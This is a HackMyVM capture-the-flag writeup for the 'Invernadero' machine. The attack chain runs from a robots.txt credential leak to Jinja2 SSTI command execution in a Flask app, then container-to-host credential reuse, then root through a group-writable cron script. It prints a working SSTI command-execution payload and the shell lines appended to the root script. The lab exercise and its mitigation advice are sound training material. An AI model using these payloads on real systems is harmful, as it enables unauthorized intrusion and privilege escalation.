---
layout: page
title: "Invernadero - HackMyVM Writeup"
subtitle: "Complete walkthrough of a robots.txt credential leak, Jinja2 SSTI in a Flask alert preview, container-to-host MQTT credential reuse, and a group-writable root cron script with append and overwrite validation"
permalink: /ctf/writeups/hackmyvm/invernadero/
platform: hackmyvm
machine_name: "Invernadero"
difficulty: Easy
os: Linux
---

## Machine Information

<div class="hmv-info-card">
  <div class="hmv-card-header">
    <div class="htb-header-left">
      <img src="{{ page.avatar_url | default: ('/assets/images/machines/' | append: page.machine_name | downcase | replace: ' ', '-' | replace: '_', '-' | append: '.png') | relative_url }}" alt="Invernadero" class="hmv-avatar-glow" onerror="this.src='{{ '/assets/images/logo.png' | relative_url }}';" />
      <div>
        <h3 class="hmv-machine-title">Invernadero</h3>
        <span style="font-size: 0.85rem; color: var(--text-secondary);">Linux</span>
      </div>
    </div>
    <span class="hmv-diff-badge easy">EASY</span>
  </div>

  <div class="hmv-meta-row" style="grid-template-columns: repeat(4, 1fr);">
    <div class="hmv-meta-col">
      <span class="hmv-meta-label">Platform</span>
      <span class="hmv-meta-val orange">HackMyVM</span>
    </div>
    <div class="hmv-meta-col">
      <span class="hmv-meta-label">OS</span>
      <span class="hmv-meta-val">Linux</span>
    </div>
    <div class="hmv-meta-col">
      <span class="hmv-meta-label">Difficulty</span>
      <span class="hmv-meta-val">Easy</span>
    </div>
    <div class="hmv-meta-col">
      <span class="hmv-meta-label">IP Address</span>
      <span class="hmv-meta-val" style="font-family: monospace; font-size: 0.95rem;">DHCP</span>
    </div>
  </div>
</div>

## Attack Path Overview

```mermaid
flowchart TD
    A["Recon: OpenSSH 10.3 on 22, Apache 2.4.68 on 80, Flask IoT Dashboard on 8080"] --> B["/static/robots.txt leaks dashboard credentials admin:admin123"]
    B --> C["Authenticated POST /guardar_alerta renders mensaje_custom with render_template_string"]
    C --> D["Jinja2 SSTI executes commands as operador uid 100 inside the Docker container"]
    D --> E["Read /app/user.txt and /app/.env; recover MQTT credentials"]
    E --> F["Credential reuse: SSH admin_invernadero on the host over TCP 22"]
    F --> G["Read /home/admin_invernadero/user.txt"]
    G --> H["Group-writable /opt/invernadero/backup_logs.sh runs as root every minute"]
    H --> I["Append copy/chmod payload; read /tmp/root_flag.txt and root flag"]
    I --> J["Cleanup: remove temp flag, restore exact 347-byte script, alert rules return to baseline"]
    H -. "alternate delivery validated" .-> K["Full overwrite with root_flag_alt payload, then remove and restore original bytes"]
```

> [!NOTE]
> Invernadero is an Easy HackMyVM machine by `1icarus`, released on
> 09/09/2026. It has three numbered flags: a container flag inside the Python
> Flask container, a host user flag, and a host root flag. Only the host user
> and host root flags are HackMyVM submission tiers; the container flag is an
> intermediate objective that leads to the credential leak and host access.
> Screenshots of the recon and foothold stages were captured in the lab and
> are stored in the accompanying repository; this web writeup stays text-based.

---

## Phase 1: Reconnaissance & Enumeration

### 1. Target and Port Discovery

The machine was reachable at `192.168.56.104` over the VirtualBox lab network:

| Field | Value |
|-------|-------|
| IP address | `192.168.56.104` (DHCP) |
| Hostname | `server1` (host); `b8dde17535e7` (container) |
| MAC address | `08-00-27-B7-BA-40` |
| Virtual machine | `Invernadero-HMV` |
| Host OS | Alpine Linux 3.24.1 |
| Kernel | `6.18.42-0-lts #1-Alpine SMP PREEMPT_DYNAMIC 2026-08-05 07:53:12 x86_64` |
| Container OS | Alpine Linux 3.22.2 (`python:3.9-alpine`) |
| Web stack | Apache/2.4.68 (Unix) on 80; Werkzeug/3.1.8 Python/3.9.25 on 8080 |
| SSH | OpenSSH 10.3 |

A full TCP connect sweep of all 65,535 ports finished in 96.0 seconds with
three open ports:

```text
RESULT_OPEN=[22, 80, 8080] elapsed=96.0s
```

No Nmap CLI scan output was captured in this run. Services were identified
from the HTTP response headers and the SSH banner; the sweep progress is
preserved in `nmap/tcp-connect-scan.txt`, and `nmap/README.md` documents the
approach.

| Port | Protocol | Service | Evidence |
|------|----------|---------|----------|
| 22 | TCP | OpenSSH 10.3 | `SSH-2.0-OpenSSH_10.3` banner |
| 80 | TCP | Apache/2.4.68 (Unix) | Default `It works!` page; `Server: Apache/2.4.68 (Unix)` |
| 8080 | TCP | Werkzeug/3.1.8 Python/3.9.25 | Flask IoT Dashboard; `/` redirects to `/login` |

The port-80 response was a 191-byte default Alpine Apache page. Port 8080's
`Server` header identified Werkzeug and Python 3.9.25. From inside the Docker
container later, a socket probe to the gateway `172.17.0.1` found the same
three services; the container itself listened on `172.17.0.2:5000`, which is
the port Docker publishes as host TCP/8080.

### 2. Flask IoT Dashboard

The port-8080 application redirects unauthenticated requests to `/login`. The
login page title is `IoT Dashboard`, and the card heading reads
`Invernadero IoT`. The static assets include five CSS files: `base.css`,
`login.css`, `alerts.css`, `sen_s.css`, and `dashboard.css`.

Directory probing found `/alerts` (302 to `/login`), `/esp32` (405, POST only),
`/login` (200), `/logout` (302), and `/robots.txt` (500). The important find
was a Flask static file:

```bash
curl -s http://192.168.56.104:8080/static/robots.txt
```

It returned HTTP 200 with a 44-byte body:

```text
para el admin en la pagina :D
admin:admin123
```

The raw response is retained as `loot/http-8080-static-robots-raw.txt`. The
`/robots.txt` alias returns 500 because its handler in `routes.py` calls
`send_from_directory` with `main_bp.static_folder` as the directory argument,
but the `main` blueprint is created without a `static_folder`. That value is
`None`, so the call raises `TypeError`. Flask's built-in app static route still
serves the real file at `/static/robots.txt`.

### 3. Authenticated Session

Submitting `admin:admin123` to `POST /login` returned HTTP 200 and redirected to
the dashboard, confirming the leaked pair. The pre-existing alert rule had ID
`1`, so the solver recorded the baseline rule set as `[1]`. The `/alerts` page
contains the rule-creation form and displays Flask flash messages in a
`.mensaje-ok` block.

---

## Phase 2: Foothold - Jinja2 SSTI in the Alert Preview

### 1. Vulnerable Handler

After command execution was obtained, the Flask source was read from the
container. The vulnerable handler in `routes.py` is:

```python
@main_bp.route("/guardar_alerta", methods=["POST"])
@admin_required
def guardar_alerta():
    sensor = request.form["sensor"]
    condicion = str(request.form["condicion"])
    valor = float(request.form["val"])
    envdata1 = str(request.form["envio_de_datos"])

    # Nuevo parámetro vulnerable
    mensaje_custom = request.form.get("mensaje_custom", "Alerta generada")

    tipo_envio = "discord" if envdata1.startswith("https://discord.com") else "telegram"

    # VULNERABILIDAD SSTI: El input crudo pasa directamente al motor de Jinja
    try:
        mensaje_procesado = render_template_string(mensaje_custom, sensor=sensor, condicion=condicion)
    except Exception as e:
        mensaje_procesado = "Error de sintaxis en plantilla"

    nueva_regla = ReglaAlerta(
        sensor=sensor,
        condicion=condicion,
        umbral=valor,
        webhook=envdata1,
        tipo_envio=tipo_envio
    )

    db.session.add(nueva_regla)
    db.session.commit()

    # El resultado de la inyección se refleja en el frontend mediante flash()
    flash(f"Regla guardada. Vista previa: {mensaje_procesado}")
    return redirect(url_for("main.pagina_alertas"))
```

The form fields used in the requests were:

{% raw %}
```text
sensor=luz
condicion=>
val=999999
envio_de_datos=telegram
mensaje_custom={{ ... }}
```
{% endraw %}

Two behaviors shaped the automation:

- Every call to `/guardar_alerta` inserts a `ReglaAlerta` row. The helper and
  the solver therefore record the rule IDs before each request and delete the
  newly created rules with `POST /eliminar_alerta/<id>`.
- The preview is rendered inside Flask's flash block and HTML-escaped, so the
  client extracts `<div class="mensaje-ok">Regla guardada. Vista previa: ...`
  and calls `html.unescape()` on the result.

### 2. Proof of Code Execution

The arithmetic probe `{% raw %}{{ 7*7 }}{% endraw %}` appeared in the preview as
`49`, confirming server-side template evaluation. The command payload was:

{% raw %}
```jinja2
{{ cycler.__init__.__globals__.os.popen('id; hostname; pwd').read() }}
```
{% endraw %}

The flash preview returned:

```text
uid=100(operador) gid=65533(nogroup) groups=65533(nogroup),65533(nogroup)
b8dde17535e7
/app
```

The extracted preview is `loot/ssti-rce-id-preview.txt` (1,427 bytes, SHA-256
`dbaeca09e98e48eea07284f46918e10170e02a49921a2202495bc9ee453b6acf`). Container
enumeration confirmed Alpine Linux 3.22.2, `python app.py` as PID 1, only
TCP/5000 listening, and no Docker socket mounted in the container.

### 3. Container Flag and `.env`

The container flag was readable as `operador`:

```bash
cat /app/user.txt
```

```text
flag{rce_ssti_conseguido}
```

It is 26 bytes with SHA-256
`8c32aef68f287b70081e65e58cbcc3372ca48df79d689df39e9462b4a0512614`. The
Dockerfile creates the file during the image build and runs the app as
`operador`, a no-login account.

The same command channel read `/app/.env`:

```dotenv
SECRET_KEY=tu_nueva_clave_secreta_super_segura
TELEGRAM_TOKEN=
TELEGRAM_CHAT_ID=
ESP32_API_KEY=

MQTT_BROKER=172.17.0.1
MQTT_USER=admin_invernadero
MQTT_PASSWORD=admin_invernadero123
```

The captured file `loot/container-env.txt` is 182 bytes with SHA-256
`d4939d6a51ab072f4db44be92dd5c2c7d7e9d883104ac66429800068a506cc15`. The
container `README.txt` hinted at this step: after achieving SSTI, the next move
is to leave Docker or read files from it, then look at what else runs in
Docker. The `.env` answered that question.

Container capabilities were all zero (`CapEff: 0`), no host root filesystem was
mounted, and no Docker socket was available. The usable pivot was outbound SSH
to the host with the MQTT credentials.

---

## Phase 3: Container-to-Host Pivot & User Flag

SSH as `admin_invernadero` with password `admin_invernadero123` succeeded on
TCP/22:

```bash
ssh admin_invernadero@192.168.56.104
```

The session ran as `uid=1002(admin_invernadero) gid=1002(admin_invernadero)
groups=1002(admin_invernadero)` on `server1`, the same host that publishes the
Docker web service. The host user flag is 35 bytes:

```bash
cat /home/admin_invernadero/user.txt
```

```text
flag{escape_de_contenedor_exitoso}
```

SHA-256:
`984eb73ddb3e7dd06e8ee1f91bc88923a71094644dd6cdd24beda5e4f062d48b`.

Host enumeration showed `crond -f`, `httpd`, `dockerd`, `containerd`,
`mariadbd`, and the Docker proxy processes. `/proc/net/tcp` listed listeners
only on TCP/22, TCP/80, and TCP/8080; MariaDB had no TCP listener and no
Mosquitto process was observed. The user was not in the `docker` group, and
the Docker socket was `root:docker` mode `660`.

The decisive permission was on a root-executed script:

```text
-rwxrwxr-x    1 root     admin_invernadero       347 Aug 29 23:51 /opt/invernadero/backup_logs.sh
```

Its original 347 bytes have SHA-256
`037eb216f491c3a58ca69308d77ac0971cab2c3b741b376d0cbe5252f1ac099b`:

```sh
#!/bin/sh
# Sistema de respaldo automático de logs MQTT
# Ejecutado cada minuto por cron (root)

LOGDIR="/var/log/mqtt"
BACKUPDIR="/var/backups/mqtt"
TIMESTAMP=$(date +%Y%m%d_%H%M%S)

mkdir -p "$BACKUPDIR"
tar -czf "$BACKUPDIR/logs_$TIMESTAMP.tar.gz" "$LOGDIR" 2>/dev/null
echo "Backup ejecutado en $TIMESTAMP" >> /var/log/invernadero_backup.log
```

`/var/log/invernadero_backup.log` is `root:admin_invernadero` mode `664` and
gains a `Backup ejecutado en YYYYMMDD_HHMMSS` line every minute; 29-byte
`logs_<timestamp>.tar.gz` files also accumulate in `/var/backups/mqtt`. The
source directory `/var/log/mqtt` does not exist, so `tar` fails silently, but
the shell continues to the logging line and any appended commands. The root
crontab file itself is mode `600` and unreadable, but the script's permissions
and per-minute writes confirm root cron execution.

Several apparent shortcuts were checked and ruled out:

- `sudo -l` reports `admin_invernadero is not in the sudoers file`, and `doas`
  returns `Operation not permitted`.
- `/usr/local/bin/find` is a SUID-root BusyBox multi-call binary (804,616
  bytes), but BusyBox drops privileges for applets: `find -exec id` and
  symlink/shell tests returned uid `1002`, `/root` was permission denied, and
  `/etc/busybox.conf` does not exist.
- `/bin/bbsuid` only prints `Use --install to install symlinks`; `/usr/sbin/suexec`
  and standard SUID applets did not yield escalation.
- `/opt/proyecto_invernadero/.env` and `/opt/invernadero.tar.gz` contain the
  same MQTT credentials or a snapshot with the placeholder
  `MQTT_PASSWORD=TU_PASSWORD`; no additional secrets were needed.
- The `/etc/periodic` directories are empty, and no file capabilities were
  found.

---

## Phase 4: Root via the Writable Cron Script

### 1. Intended Append Route

Appending two shell lines makes root copy its flag to a readable temporary
path:

```sh
cp /root/root.txt /tmp/root_flag.txt 2>/dev/null
chmod 644 /tmp/root_flag.txt 2>/dev/null
```

The modified script is 438 bytes with SHA-256
`3da1029f5ad77b68f927a7184009429cc363461f596c594c94adc6df9b562033`. On the
next cron cycle, `/tmp/root_flag.txt` appeared as `root:root`, mode `644`, 36
bytes:

```text
flag{root_invernadero_comprometido}
```

### 2. Cleanup and Exact Restoration

The cleanup sequence was:

1. Append `rm -f /tmp/root_flag.txt` to the script.
2. Wait for the next cron cycle and confirm the temporary flag is absent.
3. Restore the original 347-byte script from Base64 by streaming into the
   existing file (`printf '%s' <b64> | base64 -d > /opt/invernadero/backup_logs.sh`)
   so ownership and mode are retained.
4. Verify size `347`, mode `775 root admin_invernadero`, SHA-256
   `037eb216f491c3a58ca69308d77ac0971cab2c3b741b376d0cbe5252f1ac099b`, and that
   the backup log continues to advance.

The manual cleanup record is `loot/host/host-cleanup-06-final-verify.txt`; the
solver recorded the same result in `loot/solver_run/cleanup.txt`.

### 3. Independent Alternative: Full Overwrite

A second delivery method was validated independently: replace the whole script
with a payload that copies `/root/root.txt` to `/tmp/root_flag_alt.txt` and
sets mode `644`, then replace it with a cleanup script that removes the
temporary file, and finally restore the original bytes. Every intermediate
script hash was checked remotely, and the helper's `finally` block attempts a
full recovery if a step fails.

```text
initial_remote_sha256=037eb216...  /opt/invernadero/backup_logs.sh
overwrite_payload_remote_sha256=3e952897...  /opt/invernadero/backup_logs.sh
overwrite_wait_seconds=5.1
644 root root 36
flag{root_invernadero_comprometido}
cleanup_payload_remote_sha256=41ba9e4d...  /opt/invernadero/backup_logs.sh
cleanup_wait_seconds=60.1
cleanup_flag_status=ABSENT
restored_original_remote_sha256=037eb216...  /opt/invernadero/backup_logs.sh
775 root admin_invernadero 347
status=verified
```

The alternate helper is `exploits/cron_overwrite_route.py` (8,167 bytes, 209
lines, SHA-256
`5704b2a9e7f3cb04c09f3b8f1021a97260a9dcd8065c67b253acfc15f9f72270`), and the
transcript is `loot/host/alt-root-overwrite-test.txt` (1,027 bytes, SHA-256
`5cf4a2c53eb20a5eb055810eb491abd85e56c67eada084566305fc6ffe751c6f`). Both
routes exploit the same ownership mistake; the append route is the intended
path used by the automated solver.

---

## Automated Exploitation

`tools/hmv_invernadero_solver.py` is an IP-only end-to-end solver. It uses the
Python 3 standard library for HTTP, parsing, and file I/O, plus `paramiko` for
SSH:

```text
Size:    24,956 bytes
Lines:   701
SHA-256: 5a17f755eeeb0a9b61e525f877bbaa3a84a95f4d246d13e58a185c03663ae464
```

```bash
python3 tools/hmv_invernadero_solver.py 192.168.56.104 --outdir loot/solver_run
```

Optional arguments are `--outdir`, `--web-port` (default 8080), `--ssh-port`
(default 22), and `--timeout` (default 180 seconds per cron wait). Exit code
`0` means solved and cleanup verified; `1` means failure.

The solver performs these stages:

1. Confirms the web root responds, then reads `/static/robots.txt` and extracts
   the administrator credentials.
2. Logs in through `POST /login` with a cookie jar and records the baseline
   alert rule IDs from `/alerts`.
3. Runs commands through `POST /guardar_alerta` using the Jinja2 SSTI payload
   and the flash-preview parser. It retries once with `sensor=temperatura` if
   the preview is missing and deletes the rule IDs created by each request.
4. Reads the container identity, `/app/user.txt`, and `/app/.env`.
5. Uses the MQTT credentials to open a Paramiko SSH session to the host, reads
   `/home/admin_invernadero/user.txt`, and verifies the backup script is
   writable.
6. Captures the original script bytes, appends the copy/chmod payload, computes
   the expected modified hash, and polls `/tmp/root_flag.txt`.
7. In a `finally` block, appends `rm -f`, waits for a cron advance and absence
   of the temp flag, restores the exact original script, verifies SHA-256, size,
   and mode, closes SSH, and removes any alert rules outside the baseline.
8. Writes the evidence files and exits `0` only when the solve and cleanup both
   succeeded.

The retained run started at `2026-12-18T18:52:12+00:00`; the root flag was
recovered at `18:53:06` (one cron cycle), and cleanup finished at `18:54:07`
(a second cycle). The summary states:

```text
machine: HackMyVM #391 Invernadero
target: 192.168.56.104
container_flag: flag{rce_ssti_conseguido}
user_flag: flag{escape_de_contenedor_exitoso}
root_flag: flag{root_invernadero_comprometido}
status: solved
cleanup: verified
finished: 2026-12-18T18:54:07+00:00
```

```text
temp_flag_removed: true
script_restored: true
temp_flag_final: ABSENT
web_rules_baseline: [1]
web_rules_final: [1]
```

An independent post-solve SSH check confirmed the restored script hash, the
absence of `/tmp/root_flag.txt`, and the host user flag
(`loot/host/verify-solver.txt`). Retained solver artifacts:

| Artifact | Size | SHA-256 |
|----------|------|---------|
| `backup-script-original.sh` | 347 B | `037eb216f491c3a58ca69308d77ac0971cab2c3b741b376d0cbe5252f1ac099b` |
| `backup-script-modified.sh` | 438 B | `3da1029f5ad77b68f927a7184009429cc363461f596c594c94adc6df9b562033` |
| `backup-script-restore.txt` | 200 B | `6fc7271d99fec5e88a422b210eb631690270a74da953c8186f6d55f34ea7c76a` |
| `cleanup.txt` | 115 B | `81e944cc5781baabf3ce1ec21b4c39bfd75b2d8fb564b22f69a3b69814d4a938` |
| `container-env.txt` | 182 B | `d4939d6a51ab072f4db44be92dd5c2c7d7e9d883104ac66429800068a506cc15` |
| `container-identity.txt` | 407 B | `02f3427ce3ab6712d1b677d539907a00512425efd2341109a63b436670ef0ad4` |
| `container_flag.txt` | 26 B | `8c32aef68f287b70081e65e58cbcc3372ca48df79d689df39e9462b4a0512614` |
| `enumeration.txt` | 528 B | `f372c0383e3601880b18fb97917919dc5d4ea9ed00b005561c363954db4c7460` |
| `flags.txt` | 120 B | `29889fb3342675ffc408be3f308026e6c234a856e3c81356c4ed7a9c0d140d08` |
| `host-identity.txt` | 374 B | `89f0dd12c62869ff1323cf8f72e2076742de792f394a39810d55adb96e35d322` |
| `root_flag.txt` | 36 B | `f33f02387e1238dc9871fe8a14d698ea2ad9b150ca68d0571b892c553ab96f8f` |
| `summary.txt` | 262 B | `59bf06d502ad26c467a822a76f0eef05ac82f24d7e151b536e12451b0375f7fb` |
| `user_flag.txt` | 35 B | `984eb73ddb3e7dd06e8ee1f91bc88923a71094644dd6cdd24beda5e4f062d48b` |

The raw `solver.log` (2,150 bytes, SHA-256
`2b823b569179015a9da21c955aff009c012b17e7368f833caf744d1fdefdd5e0`) is excluded
from the repository by `.gitignore` (`*.log`). Session cookies and raw login
cookies are also excluded.

---

## Flags

| Stage | Flag | Flag file SHA-256 |
|-------|------|-------------------|
| Container (intermediate) | `flag{rce_ssti_conseguido}` | `8c32aef68f287b70081e65e58cbcc3372ca48df79d689df39e9462b4a0512614` |
| User (host) | `flag{escape_de_contenedor_exitoso}` | `984eb73ddb3e7dd06e8ee1f91bc88923a71094644dd6cdd24beda5e4f062d48b` |
| Root (host) | `flag{root_invernadero_comprometido}` | `f33f02387e1238dc9871fe8a14d698ea2ad9b150ca68d0571b892c553ab96f8f` |

The container flag file is 26 bytes, the host user flag file is 35 bytes, and
the root flag file is 36 bytes; each includes its trailing newline. At platform
metadata collection time the machine had 54 user solves, 53 root solves, 6
writeups, and first blood to `mikisbd` for both user and root.

The lab repository also includes 11 PNG screenshots for the recon and foothold
stages, sanitized HTTP headers, source excerpts, enumeration transcripts, full
container and host evidence, the original and modified cron scripts, and the
standalone helper scripts under `exploits/`.

---

## Key Takeaways & Mitigation

1. **Sensitive files should not be served as static assets.** The dashboard
   password was sitting in `static/robots.txt`. That file is meant for crawler
   directives, not secrets, and static routes are usually publicly readable.
   Secret values belong in environment variables or a secret manager and should
   be rotated when exposed.
2. **Never render raw user input as a Jinja2 template.** Passing
   `mensaje_custom` to `render_template_string()` created RCE for any
   administrator session. User text should be passed as a template variable or
   escaped as data, never compiled as template source.
3. **Flash messages amplify SSTI.** The rendered output was reflected back
   into the next page, turning a template flaw into a reliable command-output
   channel. The preview should be plain text, and HTML escaping must be treated
   as a last line of defense, not an execution barrier.
4. **Do not reuse service credentials across trust boundaries.** The MQTT
   account in the container `.env` was also a host SSH account with the same
   password. Container secrets should be unique, least-privilege, and never
   valid on the hypervisor or host.
5. **Check ownership on root-executed files.** A script owned by root but
   group-writable by an unprivileged account is equivalent to root code
   execution. Root cron jobs, systemd units, and backup scripts should be
   writable only by root, with no group or world write bits.
6. **Cron changes are asynchronous and must be cleaned up.** The solver waited
   for a fresh cron cycle, verified the temporary flag was gone, restored the
   original bytes, and confirmed the SHA-256. Reporting only the root flag
   without proving restoration would leave the target modified.
7. **SUID is not automatically privilege escalation.** The SUID-root BusyBox
   `find` looked promising, but BusyBox's built-in privilege dropping meant it
   ran applets as uid 1002. Verifying effective UID behavior is more important
   than the mode bits.
8. **Automation should fail closed.** Each shell command in the solver creates
   persistent database state (an alert rule), so the client records the
   baseline, deletes new rules, and compares the final set with the baseline.
   Exit code 0 is returned only when both the solve and every cleanup check
   succeed.

---

*Writeup by: vulnquest58 | Date: 18 December 2026*
